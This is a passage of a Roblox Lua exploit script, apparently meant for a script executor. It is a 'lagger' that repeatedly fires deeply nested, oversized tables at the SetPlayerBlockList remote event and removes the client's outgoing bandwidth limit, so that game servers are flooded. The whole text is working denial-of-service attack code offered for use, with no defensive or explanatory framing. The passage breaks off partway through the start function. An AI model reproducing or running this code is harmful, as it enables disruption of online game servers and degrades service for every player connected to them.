local Players = game:GetService("Players")
local LocalPlayer = Players.LocalPlayer
local UserInputService = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")
local TestService = game:GetService("TestService")
local parentGui = nil
local success, coreGui = pcall(function() return game:GetService("CoreGui") end)
if success and coreGui then
    if gethui then
        parentGui = gethui()
    else
        parentGui = coreGui
    end
else
    parentGui = LocalPlayer:WaitForChild("PlayerGui")
end
local isMobile = UserInputService.TouchEnabled and not UserInputService.MouseEnabled
local LAGGER_CONFIG = isMobile and {
    TableIncrease = 270,
    Tries = 1,
    LoopWaitTime = 0.85
} or {
    TableIncrease = 270,
    Tries = 1,
    LoopWaitTime = 0.05
}
local CUSTOM_REMOTE_PATH = "RobloxReplicatedStorage.SetPlayerBlockList"
local function resolveRemote(path)
    if not path or path == "" then return nil end
    local obj = game
    local cleaned = path:gsub("^game%.", "")
    for segment in cleaned:gmatch("[^%.]+") do
        if obj then
            obj = obj[segment]
        else
            return nil
        end
    end
    return obj
end
local function getmaxvalue(val)
    local mainvalueifonetable = 499999
    if type(val) ~= "number" then return nil end
    return mainvalueifonetable / (val + 2)
end
local function bomb(tableincrease, tries)
    local maintable = {}
    local spammedtable = {}
    table.insert(spammedtable, {})
    local z = spammedtable[1]
    for i = 1, tableincrease do
        local tableins = {}
        table.insert(z, tableins)
        z = tableins
    end
    local maximum = getmaxvalue(tableincrease) or 9999999
    for i = 1, maximum do
        table.insert(maintable, spammedtable)
        if i % 5000 == 0 then task.wait() end
    end
    local remote = resolveRemote(CUSTOM_REMOTE_PATH)
    if remote then
        for i = 1, tries do
            pcall(function()
                if remote:IsA("RemoteEvent") or remote:IsA("UnreliableRemoteEvent") then
                    remote:FireServer(maintable)
                elseif remote:IsA("RemoteFunction") then
                    remote:InvokeServer(maintable)
                end
            end)
        end
    end
end
local laggerEnabled = false
local laggerThread = nil
local function startLaggerLoop()
    while laggerEnabled do
        pcall(function()
            game:GetService("NetworkClient"):SetOutgoingKBPSLimit(math.huge)
        end)
        task.spawn(function()
            bomb(LAGGER_CONFIG.TableIncrease, LAGGER_CONFIG.Tries)
        end)
        task.wait(math.max(LAGGER_CONFIG.LoopWaitTime, 0.15))
    end
end
local function stopLaggerLoop()
    laggerEnabled = false
    if laggerThread then
        coroutine.close(laggerThread)
        laggerThread = nil
    end
end
local function startLagger()
    if laggerThread then return end
    laggerEnabled = true
    laggerThread = coroutine.create(startLaggerLoop)
